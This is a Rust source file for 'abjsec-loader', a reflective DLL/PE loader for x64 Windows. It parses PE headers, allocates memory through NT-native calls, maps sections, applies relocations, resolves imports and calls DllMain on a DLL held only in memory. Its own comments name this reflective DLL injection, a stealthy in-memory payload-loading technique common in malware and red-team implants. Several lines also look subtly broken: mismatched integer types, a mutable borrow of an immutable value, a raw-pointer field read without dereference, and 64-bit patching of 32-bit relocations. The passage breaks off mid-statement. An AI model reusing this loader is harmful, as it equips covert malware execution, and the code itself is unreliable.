// ============================================================
// abjsec-loader: Reflective DLL / PE Loader
// Architecture: x64 Windows
// ============================================================
use std::ffi::c_void;
use std::ptr;

#[repr(C)]
struct ImageDosHeader {
    e_magic: u16,        // MZ
    e_lfanew: i32,       // Offset to PE header
}

#[repr(C)]
struct ImageNtHeaders64 {
    signature: u32,       // PE\0\0
    file_header: ImageFileHeader,
    optional_header: ImageOptionalHeader64,
}

#[repr(C)]
struct ImageFileHeader {
    machine: u16,
    number_of_sections: u16,
    time_date_stamp: u32,
    pointer_to_symbol_table: u32,
    number_of_symbols: u32,
    size_of_optional_header: u16,
    characteristics: u16,
}

#[repr(C)]
struct ImageOptionalHeader64 {
    magic: u16,             // 0x20B = PE32+
    major_linker_version: u8,
    minor_linker_version: u8,
    size_of_code: u32,
    size_of_initialized_data: u32,
    size_of_uninitialized_data: u32,
    address_of_entry_point: u32,
    base_of_code: u32,
    image_base: u64,
    section_alignment: u32,
    file_alignment: u32,
    major_os_version: u16,
    minor_os_version: u16,
    major_image_version: u16,
    minor_image_version: u16,
    major_subsystem_version: u16,
    minor_subsystem_version: u16,
    win32_version_value: u32,
    size_of_image: u32,
    size_of_headers: u32,
    check_sum: u32,
    subsystem: u16,
    dll_characteristics: u16,
    size_of_stack_reserve: u64,
    size_of_stack_commit: u64,
    size_of_heap_reserve: u64,
    size_of_heap_commit: u64,
    loader_flags: u32,
    number_of_rva_and_sizes: u32,
    data_directory: [ImageDataDirectory; 16],
}

#[repr(C)]
struct ImageDataDirectory {
    virtual_address: u32,
    size: u32,
}

#[repr(C)]
struct ImageSectionHeader {
    name: [u8; 8],
    virtual_size: u32,
    virtual_address: u32,
    size_of_raw_data: u32,
    pointer_to_raw_data: u32,
    pointer_to_relocations: u32,
    pointer_to_line_numbers: u32,
    number_of_relocations: u16,
    number_of_line_numbers: u16,
    characteristics: u32,
}

#[repr(C)]
struct ImageBaseRelocation {
    virtual_address: u32,
    size_of_block: u32,
    // TypeOffset entries follow
}

#[repr(C)]
struct ImageImportDescriptor {
    original_first_thunk: u32,
    time_date_stamp: u32,
    forwarder_chain: u32,
    name: u32,
    first_thunk: u32,
}

#[repr(C)]
struct ImageThunkData64 {
    address_of_data: u64,
}

#[repr(C)]
struct ImageImportByName {
    hint: u16,
    name: [u8; 1],
}

// ─── PE Loader ───
pub struct PeLoader;

impl PeLoader {
    /// Load a DLL from memory buffer (Reflective DLL Injection)
    pub fn load_from_memory(dll_data: &[u8]) -> Result<*mut c_void, &'static str> {
        unsafe {
            let dos = dll_data.as_ptr() as *const ImageDosHeader;
            if (*dos).e_magic != 0x5A4D { // "MZ"
                return Err("Invalid DOS header");
            }

            let nt_headers = dll_data.as_ptr().offset((*dos).e_lfanew as isize) as *const ImageNtHeaders64;
            if (*nt_headers).signature != 0x00004550 { // "PE\0\0"
                return Err("Invalid PE signature");
            }

            let opt = &(*nt_headers).optional_header;
            
            // Allocate memory at preferred base or any address
            let image_base = Self::allocate_image(opt.image_base, opt.size_of_image as usize)?;
            let delta = (image_base as u64).wrapping_sub(opt.image_base);

            // Copy headers
            ptr::copy_nonoverlapping(
                dll_data.as_ptr(),
                image_base as *mut u8,
                opt.size_of_headers as usize
            );

            // Copy sections
            let sections = (nt_headers as *const u8).offset(
                std::mem::size_of::<u32>() + // signature
                std::mem::size_of::<ImageFileHeader>() +
                opt.size_of_optional_header as isize
            ) as *const ImageSectionHeader;

            for i in 0..(*nt_headers).file_header.number_of_sections {
                let section = &*sections.add(i as usize);
                let dest = (image_base as *mut u8).offset(section.virtual_address as isize);
                let src = dll_data.as_ptr().offset(section.pointer_to_raw_data as isize);
                ptr::copy_nonoverlapping(src, dest, section.size_of_raw_data as usize);
            }

            // Process relocations if delta != 0
            if delta != 0 {
                Self::process_relocations(image_base, &opt.data_directory[5], delta)?;
            }

            // Resolve imports
            Self::resolve_imports(image_base, &opt.data_directory[1])?;

            // Set memory protections
            for i in 0..(*nt_headers).file_header.number_of_sections {
                let section = &*sections.add(i as usize);
                let base = (image_base as *mut u8).offset(section.virtual_address as isize);
                let size = section.virtual_size as usize;
                let protect = Self::characteristics_to_protect(section.characteristics);
                
                if protect != 0 {
                    Self::nt_protect_virtual_memory(
                        std::ptr::null_mut(),
                        &mut (base as *mut c_void),
                        &mut size,
                        protect,
                    );
                }
            }

            // Call DllMain
            if opt.address_of_entry_point != 0 {
                let entry = (image_base as *mut u8).offset(opt.address_of_entry_point as isize);
                let dll_main: extern "system" fn(*mut c_void, u32, *mut c_void) -> bool =
                    std::mem::transmute(entry);
                
                // DLL_PROCESS_ATTACH = 1
                dll_main(image_base as *mut c_void, 1, std::ptr::null_mut());
            }

            Ok(image_base as *mut c_void)
        }
    }

    unsafe fn allocate_image(preferred_base: u64, size: usize) -> Result<*mut u8, &'static str> {
        // Try preferred base first
        let addr = Self::nt_allocate_virtual_memory(
            std::ptr::null_mut(),
            preferred_base as *mut c_void,
            size,
        );
        
        if !addr.is_null() {
            return Ok(addr as *mut u8);
        }

        // Fall back to any address
        let addr = Self::nt_allocate_virtual_memory(
            std::ptr::null_mut(),
            std::ptr::null_mut(),
            size,
        );

        if addr.is_null() {
            return Err("Failed to allocate memory");
        }

        Ok(addr as *mut u8)
    }

    unsafe fn process_relocations(
        image_base: *mut u8,
        reloc_dir: &ImageDataDirectory,
        delta: u64,
    ) -> Result<(), &'static str> {
        if reloc_dir.virtual_address == 0 || reloc_dir.size == 0 {
            return Ok(()); // No relocations needed (position independent)
        }

        let mut offset = 0usize;
        while offset < reloc_dir.size as usize {
            let reloc = (image_base.offset(reloc_dir.virtual_address as isize).offset(offset as isize))
                as *const ImageBaseRelocation;
            
            if (*reloc).virtual_address == 0 {
                break;
            }

            let count = ((*reloc).size_of_block - std::mem::size_of::<ImageBaseRelocation>() as u32) / 2;
            let entries = (reloc as *const u8).offset(std::mem::size_of::<ImageBaseRelocation>() as isize) as *const u16;

            for i in 0..count {
                let entry = *entries.add(i as usize);
                let typ = entry >> 12;
                let reloc_offset = entry & 0x0FFF;

                if typ == 0 { // IMAGE_REL_BASED_ABSOLUTE
                    continue;
                }

                let patch_addr = image_base.offset(reloc.virtual_address as isize).offset(reloc_offset as isize) as *mut u64;
                
                match typ {
                    3 => { // IMAGE_REL_BASED_HIGHLOW
                        *patch_addr = (*patch_addr).wrapping_add(delta);
                    }
                    10 => { // IMAGE_REL_BASED_DIR64
                        *patch_addr = (*patch_addr).wrapping_add(delta);
                    }
                    _ => {}
                }
            }

            offset += (*reloc).size_of_block as usize;
        }

        Ok(())
    }

    unsafe fn resolve_imports(
        image_base: *mut u8,
        import_dir: &ImageDataDirectory,
    ) -> Result<(), &'static str> {
        if import_dir.virtual_address == 0 {
            return Ok(());
        }

        let mut desc = image_base.offset(import_dir.virtual_address as isize) as *const ImageImportDescriptor;

        while (*desc).name != 0 {
            let module_name = image_base.offset((*desc).name as isize) as *const i8;
            let module_name_str = std::ffi::CStr::from_ptr(module_name).to_str().map_err(|_| "Invalid module name